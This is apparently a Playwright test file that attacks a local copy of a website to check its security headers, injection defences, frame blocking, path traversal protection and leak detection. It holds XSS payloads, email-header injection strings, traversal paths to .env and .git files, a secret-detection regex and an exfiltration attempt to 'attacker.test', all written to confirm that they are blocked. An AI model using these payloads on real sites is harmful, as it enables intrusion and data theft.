// Attacks on our own copy of the site, served with the headers of netlify.toml.
import { expect, test } from '@playwright/test';
import { readFileSync, readdirSync } from 'node:fs';
import { createServer, request as rawRequest } from 'node:http';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';

const dist = fileURLToPath(new URL('../dist', import.meta.url));
const files = readdirSync(dist, { recursive: true, withFileTypes: true }).filter((f) => f.isFile()).map((f) => join(f.parentPath, f.name));

test('security headers are on every answer, errors included', async ({ request }) => {
  for (const path of ['/', '/ar/', '/robots.txt', '/missing']) {
    const h = (await request.get(path)).headers();
    expect(h['content-security-policy'], path).toContain("default-src 'none'");
    expect(h['content-security-policy']).not.toMatch(/unsafe|\*|https?:/);
    expect(h['x-content-type-options']).toBe('nosniff');
    expect(h['x-frame-options']).toBe('DENY');
    expect(h['strict-transport-security']).toContain('max-age=');
    expect(h['referrer-policy']).toBe('strict-origin-when-cross-origin');
    expect(h['permissions-policy']).toContain('camera=()');
  }
});

test('a script injected in the page does not run and cannot send data out', async ({ page }) => {
  await page.goto('/');
  const result = await page.evaluate(async () => {
    const blocked = [];
    document.addEventListener('securitypolicyviolation', (e) => blocked.push(e.effectiveDirective));
    let sink = 'allowed';
    try { document.body.innerHTML += '<img src=x onerror="window.pwned=1">'; } catch { sink = 'refused'; }
    const s = document.createElement('script');
    s.append('window.pwned=1');
    document.body.append(s);
    const b = document.createElement('button');
    try { b.setAttribute('onclick', 'window.pwned=1'); } catch { /* refused by trusted types */ }
    document.body.append(b);
    b.click();
    const sent = await fetch('https://attacker.test/').then(() => 'sent', () => 'refused');
    const f = document.createElement('form');
    f.action = 'https://attacker.test/';
    document.body.append(f);
    f.submit();
    await new Promise((r) => setTimeout(r, 200));
    return { pwned: window.pwned, sink, sent, blocked };
  });
  expect(result.pwned).toBeUndefined();
  expect(result.sink).toBe('refused');
  expect(result.sent).toBe('refused');
  expect(result.blocked).toEqual(expect.arrayContaining(['connect-src', 'form-action']));
});

test('another website cannot show this one in a frame', async ({ page }) => {
  const attacker = createServer((_, res) => res.setHeader('Content-Type', 'text/html').end('<iframe src="http://localhost:4310/"></iframe>'));
  await new Promise((r) => attacker.listen(0, '127.0.0.1', r));
  const refused = page.waitForEvent('console', (m) => /frame/i.test(m.text()));
  await page.goto(`http://127.0.0.1:${attacker.address().port}/`);
  await refused;
  await expect(page.frameLocator('iframe').locator('h1')).toHaveCount(0);
  attacker.close();
});

test('hostile text in the form stays text and cannot add a recipient', async ({ page }) => {
  await page.addInitScript(() => { HTMLAnchorElement.prototype.click = function () { window.opened = this.href; }; });
  await page.goto('/');
  const name = `"><script>alert(1)</script>$& {clinic} &text=x#`;
  const message = 'Bonjour\r\nBcc: victim@example.com\n&bcc=victim@example.com&subject=x';
  await page.locator('#f-name').fill(name);
  await page.locator('#f-message').fill(message);
  await page.locator('button[value=whatsapp]').click();
  const wa = new URL(await page.evaluate(() => window.opened));
  expect([...wa.searchParams.keys()]).toEqual(['text']);
  expect(wa.searchParams.get('text')).toContain(name);
  expect(wa.hash).toBe('');
  await page.locator('button[value=email]').click();
  const mail = new URL(await page.evaluate(() => window.opened));
  expect([...mail.searchParams.keys()]).toEqual(['subject', 'body']);
  expect(mail.pathname).not.toContain('victim');
  await expect(page.locator('script')).toHaveCount(1);
});

test('hostile addresses change nothing', async ({ page }) => {
  const dialogs = [];
  page.on('dialog', (d) => { dialogs.push(d.message()); d.dismiss(); });
  for (const p of ['/?q=<script>alert(1)</script>', '/#"><img src=x onerror=alert(1)>', '/<script>alert(1)</script>', '/ar/?lang=javascript:alert(1)']) {
    await page.goto(p);
    expect(await page.content()).not.toContain('alert(1)');
  }
  expect(dialogs).toEqual([]);
});

test('no cookie, no stored data, no request to another site', async ({ page, context }) => {
  const hosts = new Set();
  page.on('request', (r) => hosts.add(new URL(r.url()).host));
  await page.goto('/');
  await page.evaluate(() => scrollTo(0, document.body.scrollHeight));
  await page.waitForLoadState('networkidle');
  expect([...hosts]).toEqual(['localhost:4310']);
  expect(await context.cookies()).toEqual([]);
  expect(await page.evaluate(() => localStorage.length + sessionStorage.length)).toBe(0);
});

test('files outside the published folder cannot be read', async () => {
  // Raw requests: browsers and fetch tidy "../" before sending it.
  const get = (path, method = 'GET') => new Promise((ok, no) => rawRequest({ host: '127.0.0.1', port: 4310, path, method }, (r) => { r.resume(); ok(r.statusCode); }).on('error', no).end());
  for (const p of ['/../package.json', '/%2e%2e/package.json', '/..%2f..%2fpackage.json', '/assets/..%5c..%5cpackage.json', '/%00', '/%zz', '/.git/config', '/.env', '/netlify.toml', '/content/config.json', '/src/site.js'])
    expect(await get(p), p).toBe(404);
  expect(await get('/', 'POST')).toBe(405);
});

test('nothing private is published', () => {
  expect(files.length).toBeGreaterThan(30);
  for (const f of files) {
    expect(f).not.toMatch(/\.(map|env|json|mjs|toml)$/);
    const body = readFileSync(f, 'latin1');
    expect(body, f).not.toMatch(/hachicha|Demo-Pass|mongodb(\+srv)?:|BEGIN [A-Z ]*PRIVATE KEY|gh[pousr]_\w{20}|\/home\/user|D:\\dev/i);
  }
});

test('pages hold no inline script or style, and outside links are isolated', () => {
  for (const f of files.filter((x) => x.endsWith('.html'))) {
    const html = readFileSync(f, 'utf8');
    expect(html).not.toMatch(/<style|\sstyle=|\son\w+=|javascript:/i);
    expect(html.match(/<script(?! src="[^"]+" defer><\/script>)/g)).toBeNull();
    for (const [tag] of html.matchAll(/<a [^>]*target="_blank"[^>]*>/g)) expect(tag).toContain('noopener');
  }
});
